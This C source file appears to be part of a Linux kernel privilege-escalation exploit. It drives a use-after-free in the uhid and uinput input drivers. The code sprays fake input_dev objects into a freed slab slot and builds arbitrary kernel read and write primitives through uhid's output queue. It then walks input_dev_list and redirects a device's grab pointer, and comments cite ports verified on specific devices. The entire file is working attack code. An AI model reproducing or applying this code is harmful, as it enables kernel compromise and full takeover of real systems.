#include "chain.h"
#include "fake.h"
#include "spray.h"
#include "uhid.h"
#include "uinput.h"

#include <sys/mman.h>

/* One page of user memory whose successor is PROT_NONE: the kernel's
 * copy_to_user() faults on the guard byte, so uhid_char_read() takes the
 * -EFAULT path and leaves the armed outq slot (and its target) alone.
 * Every read copies n bytes into the tail of this page and asks for n+1,
 * which also keeps a stale target inside the slab's usercopy region. */
static unsigned char *g_rd_page;

static const uint8_t koz_pad_mute[2] = { 0x02, 0x02 };

static unsigned long long koz_ld64(const unsigned char *p) {
    unsigned long long v;

    memcpy(&v, p, 8);
    return v;
}

static int koz_is_kptr(unsigned long long p) {
    return (p >> 48) == 0xffff && p != ~0ULL;
}

static int koz_rd_page_setup(void) {
    if (g_rd_page)
        return 0;
    g_rd_page = mmap(NULL, 8192, PROT_READ | PROT_WRITE,
                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (g_rd_page == MAP_FAILED) {
        g_rd_page = NULL;
        return -1;
    }
    if (mprotect(g_rd_page + 4096, 4096, PROT_NONE) != 0) {
        munmap(g_rd_page, 8192);
        g_rd_page = NULL;
        return -1;
    }
    return 0;
}

int koz_chain_setup(struct koz_chain *c, struct koz_anchor *a, int pad_fd,
                    unsigned long long base, unsigned long long slide) {
    memset(c, 0, sizeof(*c));
    if (koz_rd_page_setup() < 0)
        return -1;
    c->anchor = a;
    c->pad_fd = pad_fd;
    c->base = base;
    c->slide = slide;
    c->uin_fd = -1;
    /* The carrier device must exist before the UAF: its input_dev,
     * absinfo and evdev objects are kmalloc-2k and would otherwise be
     * able to take the freed touch slot. */
    c->uin_fd = koz_uinput_create(c->abs_axis, &c->nabs);
    return 0;
}

/* The pre-filled record E always carries the write; the 4-byte EV_ABS
 * store additionally appends its own record to D->vals, which is parked
 * in the payload scratch area instead of the target. */
static unsigned long long koz_vals_target(struct koz_chain *c, unsigned etype,
                                          unsigned long long target) {
    if (etype == EV_ABS)
        return c->base + KOZ_UHID_DATA_OFF + KOZ_COFF_SCRATCH;
    return target;
}

static int koz_chain_arm_ex(struct koz_chain *c, unsigned long long target,
                            unsigned etype, unsigned ecode, int evalue,
                            unsigned abs_code) {
    unsigned char pl[KOZ_UHID_MAX_DATA];

    koz_fake_anchor_ex(pl, sizeof(pl), c->base, c->slide, target,
                       koz_vals_target(c, etype, target), etype, ecode, evalue,
                       abs_code);
    return koz_uhid_anchor_arm(c->anchor->fd, pl);
}

int koz_chain_arm(struct koz_chain *c, unsigned long long target,
                  unsigned etype, unsigned ecode, int evalue) {
    return koz_chain_arm_ex(c, target, etype, ecode, evalue, 0);
}

/* Drain the previous spray, refill the freed slot with a fresh grabbing
 * fake input_dev and run the pad report.  Deliberately no logging and no
 * extra syscalls between the drain and the report: the slot has to be
 * reclaimed before anything else can allocate on this CPU. */
static int koz_chain_fire(struct koz_chain *c) {
    unsigned char sp[KOZ_SPRAY_LEN];

    if (c->sprayed)
        koz_spray_drain();
    koz_fake_grab(sp, sizeof(sp), c->base);
    if (koz_spray_put(KOZ_SPRAY_COUNT, sp, sizeof(sp)) < 0)
        return -1;
    c->sprayed = 1;
    /* The pad handler occasionally eats a report before it reaches the
     * chain.  The pre-filled entry survives until a pass actually runs
     * and repeating the same record is idempotent, so a few blind
     * reports are free once the reclaim landed.  Four rounds matches the
     * verified profile's spray_trigger_rounds. */
    for (int r = 0; r < KOZ_PAD_REPORTS; r++) {
        (void)!koz_uhid_input2(c->pad_fd, koz_pad_mute, sizeof(koz_pad_mute));
        usleep(4000);
    }
    return 0;
}

int koz_chain_pad_write(struct koz_chain *c, unsigned long long target,
                        unsigned etype, unsigned ecode, int evalue) {
    if (koz_chain_arm_ex(c, target, etype, ecode, evalue, 0) < 0)
        return -1;
    usleep(1000);
    return koz_chain_fire(c);
}

/* One carrier write: rewrite the anchor payload, then inject the record
 * on the uinput device whose ->grab points at H. */
static int koz_chain_uc(struct koz_chain *c, unsigned long long target,
                        unsigned long long vals_target, unsigned etype,
                        unsigned ecode, int evalue, unsigned abs_code) {
    unsigned char pl[KOZ_UHID_MAX_DATA];

    koz_fake_anchor_ex(pl, sizeof(pl), c->base, c->slide, target, vals_target,
                       etype, ecode, evalue, abs_code);
    if (koz_uhid_anchor_arm(c->anchor->fd, pl) < 0)
        return -1;
    usleep(1000);
    if (etype == EV_SYN) {
        /* D admits only EV_SYN, so the leading EV_PWR record is dropped;
         * it is there to make uinput flush the following SYN_REPORT,
         * whose all-zero input_value is the actual 8 byte store. */
        if (koz_uinput_send(EV_PWR, 0, 0) < 0)
            return -1;
    } else if (koz_uinput_send(etype, ecode, evalue) < 0) {
        return -1;
    }
    usleep(1000);
    return 0;
}

int koz_chain_write_abs(struct koz_chain *c, unsigned long long target,
                        int value) {
    unsigned long long scratch;
    unsigned axis, prime;

    if (!c->uchain)
        return koz_chain_pad_write(c, target, EV_ABS, 0, value);
    if (c->nabs == 0)
        return -1;
    axis = c->abs_axis[c->abs_rot++ % c->nabs];
    scratch = c->base + KOZ_UHID_DATA_OFF + KOZ_COFF_SCRATCH;
    if (c->abs_val[axis] == value) {
        /* uinput drops an EV_ABS event whose value equals the axis's own
         * absinfo value; preload a distant one through the scratch slot. */
        prime = value ^ 0x5a5a5a5a;
        if (koz_chain_uc(c, scratch, scratch, EV_ABS, axis, (int)prime,
                         axis) < 0)
            return -1;
        c->abs_val[axis] = prime;
    }
    if (koz_chain_uc(c, target, scratch, EV_ABS, axis, value, axis) < 0)
        return -1;
    c->abs_val[axis] = value;
    return 0;
}

int koz_chain_write(struct koz_chain *c, unsigned long long target,
                    unsigned etype, unsigned ecode, int evalue) {
    if (etype == EV_ABS)
        return koz_chain_write_abs(c, target, evalue);
    if (c->uchain)
        return koz_chain_uc(c, target, koz_vals_target(c, etype, target),
                            etype, ecode, evalue, 0);
    return koz_chain_pad_write(c, target, etype, ecode, evalue);
}

int koz_chain_outq_read_n(struct koz_chain *c, void *out, size_t n) {
    unsigned char *dst;
    ssize_t r;

    if (!g_rd_page || n == 0 || n > 4096)
        return -1;
    dst = g_rd_page + 4096 - n;
    errno = 0;
    r = read(c->anchor->fd, dst, n + 1);
    if (r >= 0)
        return -2;              /* the queue popped: outq[0] was consumed */
    if (errno == EAGAIN)
        return 1;               /* head == tail: the arming was lost */
    if (errno != EFAULT)
        return -1;
    memcpy(out, dst, n);
    return 0;
}

int koz_chain_read_n(struct koz_chain *c, unsigned long long target,
                     void *out, size_t n) {
    if (!koz_is_kptr(target))
        return -1;
    for (int i = 0; i < 6; i++) {
        int rc;

        if (koz_chain_write(c, c->base + KOZ_UHID_OUTQ_OFF - 2, EV_PWR,
                            (unsigned)(target & 0xffff),
                            (int)((target >> 16) & 0xffffffff)) < 0)
            return -1;
        rc = koz_chain_outq_read_n(c, out, n);
        if (rc == 0)
            return 0;
        if (rc == -2)
            return -1;
        usleep(1000);
    }
    return -1;
}

/* outq[0] -> anchor (self cell), head/tail = 0x16/0.  The bootstrap
 * store puts the pointer's high half in outq[0], the head store puts its
 * low half there; a missed reclaim leaves head == tail, so retry it. */
int koz_chain_selfcell(struct koz_chain *c, int first_armed) {
    unsigned long long p0 = c->base + KOZ_UHID_OUTQ_OFF;
    unsigned char buf[16];

    if (first_armed) {
        /* the bootstrap payload was armed before the touch free */
        if (koz_chain_fire(c) < 0)
            return -1;
    } else if (koz_chain_pad_write(c, p0, EV_PWR,
                                   (unsigned)((p0 >> 16) & 0xffff),
                                   (int)(p0 >> 32)) < 0) {
        return -1;
    }
    for (int i = 0; i < 12; i++) {
        if (koz_chain_pad_write(c, c->base + KOZ_UHID_HEAD_OFF, EV_PWR, 0,
                                (int)(p0 & 0xffffffff)) < 0)
            return -1;
        if (koz_chain_outq_read_n(c, buf, 8) == 0 && koz_ld64(buf) == p0)
            return 0;
    }
    return -2;
}

/* Walk input_dev_list backwards from head.prev (newest first) and match
 * our carrier's input_id.  Each device is a 1600-byte guarded copy, so a
 * stale target stays inside kmalloc-2k's usercopy region. */
int koz_chain_uinput_arm(struct koz_chain *c) {
    unsigned long long head = KOZ_LINK_INPUT_DEVLIST + c->slide;
    unsigned long long h = c->base + KOZ_UHID_DATA_OFF + KOZ_COFF_H;

    if (c->uin_fd < 0)
        return -1;
    /* A single stale read through the carrier used to abort the whole
     * boot's chance; the head read and the list walk are read-only, so
     * retrying them a few times is safe. */
    for (int attempt = 0; attempt < 3; attempt++) {
        unsigned long long node, dev = 0;
        unsigned char buf[KOZ_IDEV_SIZE];
        int hop;

        if (koz_chain_read_n(c, head, buf, 16) < 0) {
            KOZ_LOG("[!] input_dev_list head read failed try=%d", attempt + 1);
            usleep(2000);
            continue;
        }
        node = koz_ld64(buf + 8);           /* head.prev = newest device */
        for (hop = 0; hop < 16; hop++) {
            if (!koz_is_kptr(node) || (node & 7) || node == head) {
                KOZ_LOG("[!] input_dev walk stop hop=%d node=%#llx", hop, node);
                break;
            }
            dev = node - KOZ_IDEV_NODE;
            if (koz_chain_read_n(c, dev, buf, KOZ_IDEV_SIZE) < 0) {
                KOZ_LOG("[!] input_dev read failed hop=%d", hop);
                dev = 0;
                break;
            }
            if (koz_ld64(buf + KOZ_IDEV_ID) == KOZ_UIDEV_ID_QWORD) {
                KOZ_LOG("[krn] uinput dev=%#llx hop=%d try=%d", dev, hop + 1,
                        attempt + 1);
                break;
            }
            dev = 0;
            node = koz_ld64(buf + KOZ_IDEV_NODE + 8);   /* node.prev */
        }
        if (!dev) {
            usleep(2000);
            continue;
        }
        /* Point ->grab at the anchor's fake input_handle.  Both halves go
         * through the pad chain; nothing injects into the carrier between
         * them, so the intermediate pointer is never dereferenced. */
        for (int t = 0; t < 3; t++) {
            unsigned long long got;

            if (koz_chain_pad_write(c, dev + KOZ_IDEV_GRAB, EV_ABS, 0,
                                    (int)(unsigned)(h & 0xffffffff)) < 0)
                return -1;
            if (koz_chain_pad_write(c, dev + KOZ_IDEV_GRAB + 4, EV_ABS, 0,
                                    (int)(unsigned)(h >> 32)) < 0)
                return -1;
            if (koz_chain_read_n(c, dev + KOZ_IDEV_GRAB, buf, 64) < 0)
                continue;
            got = koz_ld64(buf);
            KOZ_LOG("[%c] grab try %d got=%#llx want=%#llx",
                    got == h ? '+' : '-', t + 1, got, h);
            if (got == h) {
                c->uchain = 1;
                return 0;
            }
        }
        return -1;
    }
    return -1;
}

/* Disarm the outq.  uhid_char_release() kfree()s every non-NULL outq
 * slot and outq[0] still points at the last read target; an all-zero
 * record stores NULL there, so releasing the anchor can only kfree(NULL).
 * One EV_SYN record writes the same eight zero bytes as the pad path
 * (EV_ABS would be at the mercy of the fuzz dword at outq+12).  head and
 * tail are deliberately left alone and nothing is read back: this is the
 * exact shape the verified PMX110 port uses, and extra outq operations are
 * what the d60 run died on. */
int koz_chain_quiesce(struct koz_chain *c) {
    int rc = -1;

    if (!c->anchor || c->anchor->fd < 0)
        return -1;
    for (int i = 0; i < 3 && rc != 0; i++)
        if (koz_chain_write(c, c->base + KOZ_UHID_OUTQ_OFF, EV_SYN, 0, 0) == 0)
            rc = 0;
    KOZ_LOG("[%c] outq disarmed rc=%d", rc == 0 ? '+' : '-', rc);
    return rc;
}
